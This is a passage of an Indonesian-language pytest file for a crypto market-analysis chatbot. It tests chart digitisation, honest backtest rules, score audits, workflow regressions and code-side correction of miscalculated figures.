    dipanggil, prompt = [], {}
    bot.data_rilis = lambda *a: (dipanggil.append(a), "### PETA RILIS CPI")[1]
    bot.run_claude = lambda p, *a, **k: (prompt.__setitem__("p", p), ("ok", None))[1]
    try:
        for teks, harus in [("apa yang terjadi pada harga btc pada saat cpi bulan september 2026", True),
                            ("cpi kemarin bikin btc turun ga?", True),
                            ("core pce bulan lalu gimana", True),
                            ("harga btc sekarang berapa", False)]:
            dipanggil.clear(); prompt.clear()
            bot.process("tok", "9", teks)
            sampai = "### PETA RILIS CPI" in prompt.get("p", "")
            assert bool(dipanggil) is harus and sampai is harus, (teks, dipanggil, sampai)
            if teks.startswith("apa yang terjadi"):
                assert dipanggil[0][1] == "CPI" and dipanggil[0][2] == "BTC", dipanggil
    finally:
        (bot.JEJAK_PATH, bot.simpan_riwayat, bot.send_message, bot.data_rilis,
         bot.run_claude, bot.data_mentah_pasar, bot.data_mentah_crypto) = asli


def test_uji_acak_ppi_per_blok_bukan_per_bulan():
    """Inflasi berautokorelasi (PPI 0,47, kejutan CPI 0,42 pada lag satu bulan). Mengocok
    bulan satu per satu menghancurkan autokorelasi itu, sehingga korelasi sungguhan
    terlihat jauh lebih langka dari kenyataan. Versi pertama melaporkan p=0,000 dengan
    cara itu; per blok 12 bulan, angka yang jujur p=0,0135 — sekitar 13 kali lebih lemah."""
    pc = _pc()
    assert pc.BLOK_ACAK >= 6, "blok harus cukup panjang untuk mempertahankan autokorelasi"
    n = 96
    x = [float(i % 7) for i in range(n)]
    y = [float((i * 3) % 5) for i in range(n)]
    h = pc.uji_acak(x, y, putaran=200)
    assert h["blok_bulan"] == pc.BLOK_ACAK
    # Benih tetap = hasil bisa diulang orang lain.
    assert pc.uji_acak(x, y, putaran=200) == h


def test_ppi_cpi_mengakui_bias_revisi():
    """Angka PPI dari FRED adalah versi revisi terakhir, bukan yang tersedia saat rilis.
    Tidak bisa diukur dari sumber gratis — jadi wajib diakui ke model, bukan didiamkan."""
    src = open(os.path.join(AKAR, "cloud", "ppi_cpi.py"), encoding="utf-8").read()
    i = src.index('"wajib_dibaca"')
    assert "REVISI TERAKHIR" in src[i:i + 1600]


@pytest.mark.parametrize("teks,simbol", [
    ("emas setelah rilis ppi hari ini gimana?", "GC=F"),
    ("gold gimana?", "GC=F"),
    ("perak naik?", "SI=F"),
])
def test_judul_aset_mengenali_emas_dan_perak(teks, simbol):
    """_ALIAS_KOIN hanya memuat alias crypto. Tanpa peta non-crypto, "emas gimana?" dianggap
    TIDAK menyebut asetnya, sehingga judul "aset itu yang aku baca dari pesanmu" menyala
    untuk SETIAP pertanyaan emas — dan menampilkan kode Yahoo "GC=F" yang tak terbaca."""
    assert bot._disebut_di_pesan(teks, simbol)
    assert bot.judul_aset(simbol, teks, None) == ""


def test_judul_aset_tidak_menampilkan_kode_yahoo():
    import time as _t
    asli = bot._muat_riwayat
    bot._muat_riwayat = lambda: [dict(chat=bot._id_chat("9"), waktu=_t.time() - 1800,
                                      waktu_utc="x", pesan="btc naik sampai berapa?",
                                      balasan="BTC $81.150.", angka_kunci=[])]
    try:
        j = bot.judul_aset("GC=F", "bagaimana pandanganmu?", "9", asal="lanjut")
        assert "emas" in j and "GC=F" not in j, j
    finally:
        bot._muat_riwayat = asli


def _sx():
    jalur = os.path.join(AKAR, "cloud")
    if jalur not in sys.path:
        sys.path.insert(0, jalur)
    import sentix
    return sentix


FIXTURE_SENTIX = os.path.join(AKAR, "tests", "fixtures", "sentix_20260905.png")
# Angka RESMI yang tercetak di legenda grafik itu: "sentix Sentiment Bitcoins H1: 0.324".
LEGENDA_SENTIX = 0.324


def test_sentix_digitasi_cocok_dengan_legenda_resmi():
    """KEBENARAN ACUAN, bukan pemeriksaan-diri.

    Pemeriksa geometri (jarak label rata, label nol segaris garis nol, nilai dalam [-1,1])
    SEMUANYA lolos pada digitasi yang salah: bilah judul grafik berwarna biru tua mirip
    garis sentimen, jadi rata-rata tiap kolom tertarik ke atas. Hasilnya 0,55 padahal
    legenda 0,324, dan 69 dari 137 minggu terbaca "optimis ekstrem" dengan NOL minggu
    pesimis. Yang menangkapnya cuma perbandingan dengan angka resmi — maka itu jadi tes.
    """
    pytest.importorskip("PIL")
    from datetime import date
    sx = _sx()
    deret, kal = sx.digitasi(FIXTURE_SENTIX, date(2026, 9, 5))
    assert abs(deret[-1][1] - LEGENDA_SENTIX) <= 0.02, deret[-1]
    # Skala dari geometri: 0,1 per ~27 piksel, nol di baris 220,5 pada grafik ini.
    assert abs(kal["px_per_satuan"] / 10 - 27.17) < 0.5
    nilai = [v for _, v in deret]
    # Sebaran harus mirip grafiknya: garis jelas turun di bawah nol berkali-kali.
    assert sum(1 for v in nilai if v < 0) > 30, "digitasi tercemar: nyaris tak ada nilai negatif"
    assert min(nilai) < -0.2 and max(nilai) < 0.7
    # Tanggal: dari Jan 2024 sampai dekat tanggal grafik.
    assert deret[0][0].year == 2024 and deret[0][0].month == 1
    assert abs((date(2026, 9, 5) - deret[-1][0]).days) <= 14


FIXTURE_SENTIX_2 = os.path.join(AKAR, "tests", "fixtures", "sentix_20261203.png")
BTC_FIXTURE = os.path.join(AKAR, "tests", "fixtures", "btc_harian_2024_2026.json")
# Label resmi titik terakhir pada grafik desain baru itu: "-0.15".
LABEL_SENTIX_2 = -0.15


def _btc_fixture():
    from datetime import date
    return {date.fromisoformat(t): v
            for t, v in json.load(open(BTC_FIXTURE, encoding="utf-8")).items()}


def test_sentix_desain_baru_cocok_dengan_label_resmi_dan_harga_btc():
    """Desember 2026 sentix mendesain ulang grafiknya: alamat gambar pindah, warna & zona
    berubah, dan sumbu waktu hanya teks bulan. Sumbu nilai dari garis nol + grid 0,2 (dicek
    silang ke batas zona 0,35); sumbu waktu dari pencocokan garis BTC di grafik dengan harga asli."""
    pytest.importorskip("PIL")
    from datetime import date
    sx = _sx()
    deret, kal = sx.digitasi(FIXTURE_SENTIX_2, date(2026, 12, 3), harga=_btc_fixture())
    assert kal["desain"] == 2 and kal["korelasi_btc"] >= 0.99
    assert abs(deret[-1][1] - LABEL_SENTIX_2) <= 0.01, deret[-1]
    assert deret[-1][0] == date(2026, 11, 29)
    assert abs(kal["px_per_satuan"] - 495) < 2
    nilai = [v for _, v in deret]
    assert 100 <= len(nilai) <= 108                       # ~2 tahun mingguan
    assert min(nilai) < -0.25 and max(nilai) > 0.45       # sebaran sesuai grafik


def test_sentix_sumbu_yang_memanjang_tetap_terbaca():
    """20 Des 2026 sentimen jatuh ke -0,40 dan sumbunya memanjang ke -0,6. Kalibrasi lama
    menuntut garis bawah di -0,4, jadi blok Sentix gagal di semua analisa crypto."""
    Image = pytest.importorskip("PIL.Image")
    sx = _sx()
    im = Image.open(os.path.join(AKAR, "tests", "fixtures", "sentix_20261220.png")).convert("RGB")
    kal = sx.kalibrasi_2(im.load(), *im.size)
    assert abs((kal["bawah"] - kal["nol"]) / kal["px_per_satuan"] - 0.6) < 0.01
    garis = sx._garis(im.load(), kal, sx.WARNA_GARIS_2, 30)
    akhir = (kal["nol"] - garis[max(garis)]) / kal["px_per_satuan"]
    assert abs(akhir - (-0.22)) <= 0.01                                # label resminya -0.22


def test_sentix_grid_berganti_skala_tetap_ditolak(monkeypatch):
    """Bila garis bantu kelak berarti 0,25 per langkah, angkanya salah 25% tanpa tanda apa pun."""
    Image = pytest.importorskip("PIL.Image")
    sx = _sx()
    monkeypatch.setattr(sx, "LANGKAH_GRID_2", 0.25)
    im = Image.open(FIXTURE_SENTIX_2).convert("RGB")
    with pytest.raises(sx.GagalKalibrasi, match="batas zona merah"):
        sx.kalibrasi_2(im.load(), *im.size)


def test_sentix_desain_baru_menolak_bila_garis_btc_tak_cocok():
    """Harga yang tidak cocok (diacak) harus ditolak, bukan dipaksakan jadi tanggal."""
    pytest.importorskip("PIL")
    import random
    from datetime import date
    sx = _sx()
    harga = _btc_fixture()
    nilai = list(harga.values())
    random.Random(3).shuffle(nilai)
    acak = dict(zip(harga, nilai))
    with pytest.raises(sx.GagalKalibrasi):
        sx.digitasi(FIXTURE_SENTIX_2, date(2026, 12, 3), harga=acak)


def test_sentix_menolak_grafik_yang_tata_letaknya_berubah(tmp_path):
    """Angka salah yang terlihat presisi jauh lebih berbahaya daripada 'tidak tersedia'."""
    Image = pytest.importorskip("PIL.Image")
    from datetime import date
    sx = _sx()
    kosong = str(tmp_path / "putih.png")
    Image.new("RGB", (710, 376), (255, 255, 255)).save(kosong)
    with pytest.raises(sx.GagalKalibrasi):
        sx.digitasi(kosong, date(2026, 9, 5))


@pytest.mark.parametrize("v,kata", [(0.45, "OPTIMIS EKSTREM"), (0.35, "OPTIMIS EKSTREM"),
                                    (0.32, "netral condong optimis"),
                                    (0.1, "netral condong optimis"),
                                    (-0.1, "netral condong pesimis"),
                                    (-0.35, "PESIMIS EKSTREM")])
def test_sentix_zona(v, kata):
    assert kata in _sx().zona(v)


def test_sentix_uji_kontrarian_menilai_tiap_sisi_terpisah():
    """Menuntut kedua sisi cukup sampel sebelum mengatakan apa pun mengubur temuan yang
    relevan: sisi optimis n=15 memperlihatkan BTC naik LEBIH dari rata-rata sesudah zona
    'peringatan'. User yang menjual di zona merah perlu tahu itu."""
    from datetime import date, timedelta
    sx = _sx()
    awal = date(2024, 1, 1)
    harga = {awal + timedelta(days=i): 100.0 * (1.002 ** i) for i in range(900)}
    deret = [((awal + timedelta(days=7 * i)).isoformat(), 0.45 if i % 4 == 0 else 0.0)
             for i in range(110)]
    h = sx.uji_kontrarian(deret, harga)
    assert h["optimis_ekstrem"]["n"] >= 5 and h["pesimis_ekstrem"]["n"] == 0
    assert "optimis ekstrem (n=" in h["vonis"] and "terlalu sedikit" in h["vonis"]
    assert "tumpang tindih" in h["vonis"], "keterbatasan sampel wajib disebut"


def test_sentix_wajib_dibaca_membawa_batasnya():
    """Tiga salah baca yang paling mungkin, semuanya harus sampai ke model."""
    src = open(os.path.join(AKAR, "cloud", "sentix.py"), encoding="utf-8").read()
    i = src.index('"wajib_dibaca"')
    blok = src[i:i + 1500]
    assert "bukan VALUASI" in blok          # user sempat menyebutnya pengukur valuasi
    assert "KONTRARIAN" in blok
    assert "BUKAN timeframe 1 jam" in blok   # "H1" di legenda = horizon 1 bulan


def test_sentix_terjangkau_dari_analisa_crypto():
    """Modul yang tidak pernah dipanggil sama saja tidak ada — kesalahan yang baru saja
    terjadi pada ppi_cpi.py."""
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    i = src.index("def data_mentah_crypto(")
    j = src.index(chr(10) + "def ", i + 10)
    assert '"cloud/sentix.py"' in src[i:j], "sentix harus dijalankan di brief crypto"
    assert '("sentix.py", "sentix"' in src, "atribusi sumbernya harus ada"


def _dv():
    jalur = os.path.join(AKAR, "cloud")
    if jalur not in sys.path:
        sys.path.insert(0, jalur)
    import deviasi
    return deviasi


def _candles_deviasi(dengan_deviasi=True, rebut=True):
    """Range di 100-110 selama 60 candle, lalu (opsional) deviasi ke 94 selama 6 candle,
    lalu (opsional) close kembali di atas zona. Bentuk yang sama dengan NEAR Agustus."""
    c, ts = [], 0
    def tambah(o, h, l, cl):
        nonlocal ts
        c.append([ts, o, h, l, cl, 1000.0])
        ts += 86400000
    for i in range(60):
        dasar = 100 + (i % 10)            # bolak-balik, lantai 100 disentuh berkali-kali
        tambah(dasar + 0.5, dasar + 1.5, dasar - 0.5 if i % 10 else 99.5, dasar + 0.8)
    if dengan_deviasi:
        # Dangkal: stop di bawah low deviasi masih cukup dekat untuk R:R >= 1. Versi
        # pertama fixture ini menyapu sampai 93,5 dan setupnya (dengan benar) ditolak
        # karena targetnya lebih dekat daripada stopnya.
        for lv in (99.0, 98.5, 98.0, 98.5, 99.0):
            tambah(lv + 0.5, lv + 1.0, lv - 0.5, lv)
    if rebut:
        tambah(99.0, 102.5, 98.8, 102.2)
    return c


def test_deviasi_terpicu_pada_bentuk_setup_mentor():
    dv = _dv()
    c = _candles_deviasi()
    s = dv.cek_candle(c, len(c) - 1)
    assert s, "range -> deviasi -> rebut kembali harus terpicu"
    assert s["low_deviasi"] < s["support"] < s["masuk"] < s["target"]
    assert s["stop"] < s["low_deviasi"], "stop di BAWAH low deviasi"
    assert s["lama_deviasi"] >= 1 and s["rr"] >= dv.RR_MIN


def test_deviasi_tidak_terpicu_tanpa_sapuan_atau_tanpa_rebut():
    dv = _dv()
    tanpa_rebut = _candles_deviasi(rebut=False)
    assert dv.cek_candle(tanpa_rebut, len(tanpa_rebut) - 1) is None, "belum direbut kembali"
    tanpa_deviasi = _candles_deviasi(dengan_deviasi=False)
    assert dv.cek_candle(tanpa_deviasi, len(tanpa_deviasi) - 1) is None, "tidak ada sapuan"


def test_deviasi_tidak_melihat_ke_depan():
    """Deteksi di candle i hanya boleh bergantung pada candle sampai i. Backtest yang
    diam-diam memakai candle sesudahnya terlihat luar biasa dan tidak bisa diulang."""
    dv = _dv()
    c = _candles_deviasi()
    i = len(c) - 1
    a = dv.cek_candle(c, i)
    ekor = c + [[c[-1][0] + 86400000 * k, 50.0, 200.0, 10.0, 150.0, 1.0] for k in range(1, 30)]
    b = dv.cek_candle(ekor, i, dv.siapkan(ekor))
    assert a == b


def test_deviasi_stop_dan_target_candle_sama_dihitung_stop():
    """Dari OHLC tidak bisa diketahui mana yang tersentuh duluan. Menganggap target duluan
    adalah cara paling sunyi membuat backtest terlihat lebih bagus dari kenyataan."""
    dv = _dv()
    c = _candles_deviasi()
    s = dv.cek_candle(c, len(c) - 1)
    c.append([c[-1][0] + 86400000, s["masuk"], s["target"] + 1, s["stop"] - 1, s["masuk"], 1.0])
    r, alasan, _ = dv.hasil_perdagangan(c, s)
    assert alasan == "stop" and r < -1.0      # -1R dikurangi biaya


def test_deviasi_menolak_sumber_close_only(monkeypatch):
    """Deviasi adalah sapuan SUMBU di bawah zona. Tanpa high/low asli sapuan itu tidak
    pernah terlihat, jadi candle close-only harus ditolak, bukan dinilai 'tidak ada setup'."""
    dv = _dv()
    import indicators
    monkeypatch.setattr(indicators, "fetch_base",
                        lambda *a, **k: ([[0, 1, 1, 1, 1, 0]] * 100, "coingecko",
                                         "approx_close_only", None))
    monkeypatch.setattr(indicators, "resolve_cg_id", lambda s: "x")
    h = dv.analisa("NEAR", "1d")
    assert "close-only" in h["tidak_tersedia"]


def test_deviasi_satu_aturan_untuk_bot_dan_backtest():
    """Kalau pendeteksi untuk analisa langsung dan untuk backtest dipisah, yang dipakai bot
    pelan-pelan menyimpang dari yang teruji tanpa ada yang tahu."""
    src = open(os.path.join(AKAR, "cloud", "uji_deviasi.py"), encoding="utf-8").read()
    assert "import deviasi as dv" in src and "dv.cek_candle(" in src
    assert "def cek_candle" not in src


def test_deviasi_terjangkau_dari_analisa_crypto():
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    i = src.index("def data_mentah_crypto(")
    j = src.index(chr(10) + "def ", i + 10)
    assert '"cloud/deviasi.py"' in src[i:j]


def test_angka_uji_deviasi_konsisten_di_semua_tempat():
    """Angka hasil uji muncul di tiga tempat: konstanta di deviasi.py, catatan wajib-baca
    yang ikut ke brief, dan dokumen gaya. Kalau salah satu diperbarui sendirian, bot akan
    mengutip angka yang sudah tidak benar — dan tidak ada yang error."""
    dv = _dv()
    doc = open(os.path.join(AKAR, "cloud", "data", "gaya_kalimasada.md"),
               encoding="utf-8").read()
    blok = open(os.path.join(AKAR, "cloud", "prompts", "chat.md"), encoding="utf-8").read()
    for tf, h in dv.HASIL_UJI.items():
        e = f"{h['ekspektansi_r']:+.3f}".replace(".", ",").replace("+", "")
        assert e in dv.WAJIB_DIBACA.replace(".", ",") or str(h["ekspektansi_r"]) in dv.WAJIB_DIBACA
        assert str(h["n"]) in doc.replace(".", "") or f"{h['n']:,}".replace(",", ".") in doc
        assert e in doc.replace(".", ","), (tf, e)
        assert e in blok.replace(".", ","), (tf, e)
    # Vonis H1 harus keras di semua tempat: 19 dari 20 koin negatif.
    for teks in (dv.WAJIB_DIBACA, doc, blok):
        assert "H1" in teks and ("rugi" in teks.lower() or "RUGI" in teks)


def test_dokumen_gaya_menyebut_bias_seleksi_chart_mentor():
    """Sepuluh chart yang dikirim semuanya contoh BERHASIL. Tanpa menyebut itu, deretan
    chart terbaca seperti bukti tingkat keberhasilan."""
    doc = open(os.path.join(AKAR, "cloud", "data", "gaya_kalimasada.md"),
               encoding="utf-8").read()
    assert "yang gagal tidak diposting" in doc
    assert "funding tidak dihitung" in doc.lower() or "funding** tidak dihitung" in doc.lower()
    assert "delisting tidak ikut" in doc


def _nr():
    jalur = os.path.join(AKAR, "cloud")
    if jalur not in sys.path:
        sys.path.insert(0, jalur)
    import naratif
    return naratif


def test_bobot_skor_naratif_sesuai_slide_video():
    """Bobotnya dibaca dari SLIDE, bukan dari transkrip: transkrip menyebut kriteria pertama
    "kekuatan naratif" dan tidak mengucapkan tiga bobotnya. Totalnya harus 100."""
    nr = _nr()
    assert nr.BOBOT == {"katalis": 20, "tokenomics": 20, "tam": 15, "tim_vc": 15,
                        "likuiditas": 10, "timing": 10, "revenue": 10}
    assert sum(nr.BOBOT.values()) == 100
    assert nr.vonis(3.51) == "LAYAK DIKEJAR"
    assert nr.vonis(3.5) == "WATCHLIST"          # slide: "> 3,5" layak, "2,5-3,5" watchlist
    assert nr.vonis(2.5) == "WATCHLIST"
    assert nr.vonis(2.49) == "HINDARI"


def test_skor_tertimbang_menolak_skor_sebagian():
    """Skor sebagian yang dibaca sebagai skor akhir adalah salah baca yang paling mudah."""
    nr = _nr()
    penuh = {"katalis": 4, "tokenomics": 2, "tam": 4, "tim_vc": 4, "likuiditas": 3,
             "timing": 3, "revenue": 5}
    assert nr.skor_tertimbang(penuh) == 3.5
    kurang = dict(penuh)
    kurang["katalis"] = None
    assert nr.skor_tertimbang(kurang) is None


@pytest.mark.parametrize("float_p,skor", [(95, 5), (80, 5), (65, 4), (45, 3), (22.2, 2), (8, 1),
                                          (None, None)])
def test_skor_tokenomics_dari_float(float_p, skor):
    assert _nr().skor_tokenomics(float_p) == skor


def test_skor_likuiditas_menolak_volume_tipis():
    nr = _nr()
    assert nr.skor_likuiditas(500_000, 10_000_000) == 1     # rasio 5% tapi volume < $1jt
    assert nr.skor_likuiditas(745_072_481, 17_106_073_973) == 3
    assert nr.skor_likuiditas(None, 1e9) is None


def _brief_naratif(tok=2, lik=3, rev=5):
    data = {"kriteria": {"tokenomics": {"skor": tok}, "likuiditas": {"skor": lik},
                         "revenue": {"skor": rev}}}
    return bot.PENANDA_NARATIF + " (naratif.py) - HYPE" + chr(10) + json.dumps(data)


def test_audit_skor_naratif_menegakkan_kriteria_terukur_kode():
    """Menaikkan skor tokenomics dari 2 ke 4 adalah cara paling sunyi membuat koin favorit
    lolos ambang: 3,50 WATCHLIST jadi 3,90 LAYAK DIKEJAR."""
    body = ("Kekuatan katalis 4 · Tokenomics 4 · Ukuran pasar 4 · Tim & VC 4 · Likuiditas 3 · "
            "Timing siklus 3 · Revenue 5" + chr(10) + "Skor tertimbang 3,90 → LAYAK DIKEJAR")
    baru, cat = bot.audit_skor_naratif(body, _brief_naratif())
    assert "Tokenomics 2" in baru and "3,50" in baru and "WATCHLIST" in baru
    assert "LAYAK DIKEJAR" not in baru
    assert len(cat) == 3


def test_audit_skor_naratif_menghitung_ulang():
    body = ("Kekuatan katalis 4 · Tokenomics 2 · Ukuran pasar 4 · Tim & VC 4 · Likuiditas 3 · "
            "Timing siklus 3 · Revenue 5" + chr(10) + "Skor tertimbang 3,70 → LAYAK DIKEJAR")
    baru, cat = bot.audit_skor_naratif(body, None)
    assert "3,50" in baru and "WATCHLIST" in baru


def test_audit_skor_naratif_tidak_menebak_baris_tak_lengkap():
    """Menebak angka yang hilang lebih buruk daripada tidak memeriksa."""
    body = "Kekuatan katalis 4 · Tokenomics 2" + chr(10) + "Skor tertimbang 3,70"
    assert bot.audit_skor_naratif(body, None) == (body, [])


def test_audit_skor_naratif_hanya_membaca_baris_skor():
    """Kalimat di paragraf lain seperti "revenue 5 tahun terakhir" tidak boleh terbaca
    sebagai skor revenue."""
    body = ("Revenue 5 tahun terakhir tumbuh." + chr(10) +
            "Kekuatan katalis 4 · Tokenomics 2 · Ukuran pasar 4 · Tim & VC 4 · Likuiditas 3 · "
            "Timing siklus 3 · Revenue 1" + chr(10) + "Skor tertimbang 3,10")
    baru, cat = bot.audit_skor_naratif(body, None)
    assert "Revenue 5 tahun" in baru
    assert "3,10" in baru and not cat


def test_audit_skor_naratif_dipanggil_di_jalur_kirim():
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    assert "body, _koreksi_naratif = audit_skor_naratif(body, brief)" in src


def test_naratif_terjangkau_lewat_process_sungguhan():
    """Skrip yang tidak dipanggil sama saja tidak ada. Pemeriksaan pertama keterjangkauan ini
    memakai frasa yang juga ada di instruksi blok prompt, sehingga melaporkan data sampai
    padahal naratif.py tidak pernah dipanggil - maka penandanya kini khusus data."""
    import tempfile as _tf
    asli = (bot.JEJAK_PATH, bot.simpan_riwayat, bot.send_message, bot.data_naratif,
            bot.run_claude, bot.data_mentah_crypto, bot.data_mentah_pasar, bot.data_proyeksi,
            bot.data_sebab, bot.belajar_dari)
    bot.JEJAK_PATH = os.path.join(_tf.mkdtemp(), "d.json")
    bot.simpan_riwayat = lambda *a: None
    bot.send_message = lambda *a: True
    bot.data_mentah_crypto = lambda *a, **k: "### DATA"
    bot.data_mentah_pasar = lambda *a, **k: "### DATA"
    bot.data_proyeksi = lambda *a, **k: ""
    bot.data_sebab = lambda *a, **k: ""
    bot.belajar_dari = lambda *a, **k: []
    dip, pr = [], {}
    bot.data_naratif = lambda s: (dip.append(s), bot.PENANDA_NARATIF + " - " + s)[1]
    bot.run_claude = lambda p, *a, **k: (pr.__setitem__("p", p), ("ok", None))[1]
    try:
        for teks, harus in [("skor naratif ONDO gimana?", True),
                            ("ONDO masih layak dikejar?", True),
                            ("unlock ONDO kapan?", True),
                            ("harga ONDO berapa?", False)]:
            dip.clear()
            pr.clear()
            bot.process("tok", "9", teks)
            assert bool(dip) is harus, teks
            assert (bot.PENANDA_NARATIF in pr.get("p", "")) is harus, teks
    finally:
        (bot.JEJAK_PATH, bot.simpan_riwayat, bot.send_message, bot.data_naratif,
         bot.run_claude, bot.data_mentah_crypto, bot.data_mentah_pasar, bot.data_proyeksi,
         bot.data_sebab, bot.belajar_dari) = asli
    for f in ("chat.md", "narasi.md", "analisa.md"):
        teks = open(os.path.join(AKAR, "cloud", "prompts", f), encoding="utf-8").read()
        assert bot.PENANDA_NARATIF not in teks, f


def test_dokumen_naratif_membedakan_slide_ucapan_dan_klaim():
    """Slide menulis naratif 10-40% dan stablecoin 10-15%; mentornya secara lisan mencoretnya
    jadi maks 15% dan setidaknya 30%. Klaim yang tidak cocok dengan data harus ditandai."""
    d = open(os.path.join(AKAR, "cloud", "data", "naratif_kalimasada.md"), encoding="utf-8").read()
    assert "maksimal 15%" in d and "setidaknya 30%" in d and "ETH **dicoret**" in d
    assert "tidak cocok" in d and "0,70 miliar" in d
    assert "Tidak ada API unlock" in d
    blok = open(os.path.join(AKAR, "cloud", "prompts", "chat.md"), encoding="utf-8").read()
    assert "BLOK: naratif-mentor" in blok and "0,70 miliar" in blok


def test_curl_modul_baru_memakai_utf8():
    """subprocess text=True memakai encoding bawaan OS. Di Windows (cp1252) RSS berita yang
    memuat karakter non-ASCII mematikan thread pembacanya diam-diam dan datanya kosong -
    dan di runner Linux bug ini tidak pernah terlihat."""
    for f in ("naratif.py", "ppi_cpi.py", "sentix.py"):
        src = open(os.path.join(AKAR, "cloud", f), encoding="utf-8").read()
        assert "capture_output=True, text=True, timeout" not in src, f


def _bash_nyata():
    """bash yang memahami path repo. Di Windows, `bash` di PATH bisa berupa bash WSL yang
    melihat sistem berkas lain — pakai bash milik Git kalau ada."""
    import shutil
    git = shutil.which("git")
    if os.name == "nt" and git:
        for kandidat in (os.path.join(os.path.dirname(os.path.dirname(git)), "bin", "bash.exe"),
                         os.path.join(os.path.dirname(os.path.dirname(git)), "usr", "bin", "bash.exe")):
            if os.path.exists(kandidat):
                return kandidat
    return shutil.which("bash")


def test_simpan_ingatan_tahan_berkas_yang_belum_ada(tmp_path):
    """REGRESI 8-16 Sep 2026: `git add` diberi cloud/data/masukan.jsonl, berkas yang baru
    ada setelah masukan pertama. git add keluar dengan kode 128 dan langkah penyimpanan
    batal di SETIAP run — 1 sukses dari 16. Balasan tetap terkirim, jadi tidak ada yang
    sadar ingatan, riwayat percakapan, dan penanda baca Telegram tidak pernah tersimpan.

    Tes ini MENJALANKAN skrip langkah itu (sampai sebelum commit) di repo sementara yang
    sengaja tidak punya masukan.jsonl, bukan mencocokkan teksnya.
    """
    import subprocess
    yaml = pytest.importorskip("yaml")
    bash = _bash_nyata()
    if not bash:
        pytest.skip("bash tidak tersedia")
    wf = yaml.safe_load(open(os.path.join(AKAR, ".github", "workflows", "bot.yml"),
                             encoding="utf-8"))
    langkah = next(s for j in wf["jobs"].values() for s in j["steps"]
                   if s.get("name") == "Simpan ingatan terverifikasi")
    skrip = langkah["run"].split("git commit")[0]

    repo = tmp_path / "repo"
    (repo / "cloud" / "data").mkdir(parents=True)
    git = lambda *a: subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@t",
                                     *a], cwd=repo, capture_output=True, text=True)
    git("init", "-q")
    (repo / "cloud" / "data" / "percakapan.json").write_text("{}", encoding="utf-8")
    (repo / "cloud" / "data" / "tg_batas.json").write_text("1", encoding="utf-8")
    git("add", "-A")
    git("commit", "-qm", "awal")
    # Ada perubahan yang harus disimpan; masukan.jsonl & kawan-kawan sengaja TIDAK ada.
    (repo / "cloud" / "data" / "percakapan.json").write_text('{"baru": 1}', encoding="utf-8")

    p = subprocess.run([bash, "-c", skrip], cwd=repo, capture_output=True, text=True)
    assert p.returncode == 0, p.stderr
    staged = git("diff", "--cached", "--name-only").stdout.split()
    assert "cloud/data/percakapan.json" in staged


def test_coinglass_tidak_kembali():
    """Dicabut 20 Sep 2026: API-nya berbayar, jadi alatnya selalu gagal dan setiap
    penyebutannya di prompt menyuruh model memanggil sesuatu yang pasti menolak.
    Funding/OI/likuidasi ditarik kode lewat derivatif.py & coinalyze.py."""
    import bot_oneshot as bot
    assert not any("coinglass" in x for x in bot._MCP_PASAR)
    for jalur in ((".github", "workflows", "bot.yml"),
                  (".github", "workflows", "mcp-security-scan.yml"),
                  ("cloud", ".mcp.cloud.json"),
                  ("deploy", "setup-server.sh")):
        isi = open(os.path.join(AKAR, *jalur), encoding="utf-8").read().lower()
        assert "mcp-coinglass" not in isi and "coinglass_api_key" not in isi, jalur
    for nama in ("analisa_sumber.md", "chat.md", "foto.md", "analisa.md"):
        isi = open(os.path.join(AKAR, "cloud", "prompts", nama), encoding="utf-8").read()
        assert "mcp__coinglass__" not in isi, nama


# ---- perbaikan angka OLEH KODE (run 35488414351) -----------------------------------------
# "analisa btc": balasan menulis imbalan:risiko 3,3 padahal levelnya sendiri memberi 1,62.
# Kode mencoba menyuruh model menulis ulang, lalu kehabisan waktu di batas 90 detik, jadi
# angka salahnya tetap berdiri di badan jawaban dengan peringatan di atasnya. Menukar angka
# adalah pekerjaan mekanis — tidak perlu model, tidak bisa kehabisan waktu.

_RR_SALAH = ("BIAS: AKUMULASI\nHarga saat panggilan: $100\nTarget: $130\n"
             "Invalidasi: $90\n\nRasio imbalan:risiko 3,3 — layak.")


def _imbalan(nilai):
    return {"rasio_imbalan_risiko": nilai}


def test_kode_membetulkan_rasio_rr_tanpa_model(monkeypatch):
    monkeypatch.setattr(bot, "run_claude", lambda *a, **k: (_ for _ in ()).throw(
        AssertionError("model tidak boleh dipanggil")))
    temuan = bot.audit_hitung(_RR_SALAH, _imbalan(1.62))
    assert temuan, "fixture harus memang salah"
    baru, sisa = bot.perbaiki_hitung(_RR_SALAH, temuan, imbalan=_imbalan(1.62))
    assert sisa == [] and "imbalan:risiko 1,62" in baru
    assert "BIAS: AKUMULASI" in baru and "Target: $130" in baru   # sisanya utuh


def test_kode_membetulkan_persen_tanpa_model(monkeypatch):
    monkeypatch.setattr(bot, "run_claude", lambda *a, **k: (_ for _ in ()).throw(
        AssertionError("model tidak boleh dipanggil")))
    salah = "SOL bergerak dari $214 ke $232, naik 12% sepekan."
    temuan = bot.audit_hitung(salah)
    baru, sisa = bot.perbaiki_hitung(salah, temuan)
    assert sisa == [] and "naik 8,4%" in baru


def test_kode_tidak_menukar_kalau_ARAHNYA_yang_salah(monkeypatch):
    """Arah yang keliru bukan salah ketik angka — kesimpulannya ikut salah, jadi itu
    pekerjaan model, bukan penukaran mekanis."""
    dipanggil = []

    def palsu(*a, **k):
        dipanggil.append(1)
        return None, "gagal"

    monkeypatch.setattr(bot, "run_claude", palsu)
    salah = "SOL bergerak dari $232 ke $214, naik 8% sepekan."
    temuan = bot.audit_hitung(salah)
    assert temuan
    baru, sisa = bot.perbaiki_hitung(salah, temuan)
    assert dipanggil and baru == salah and sisa


def test_perbaikan_kode_tetap_diverifikasi_ulang(monkeypatch):
    """Hasil penukaran dihitung ULANG dengan pemeriksa yang sama; kalau masih ada yang
    salah, sisanya diteruskan (ke model), bukan diam-diam dianggap beres."""
    monkeypatch.setattr(bot, "run_claude", lambda *a, **k: (None, "gagal"))
    salah = ("SOL dari $214 ke $232, naik 12% sepekan; ETH dari $100 ke $150, naik 20%, "
             "dan BTC dari $200 ke $100, naik 50%.")
    temuan = bot.audit_hitung(salah)
    assert len(temuan) == 3
    baru, sisa = bot.perbaiki_hitung(salah, temuan)
    # dua yang mekanis dibetulkan kode, yang arahnya salah tetap dilaporkan
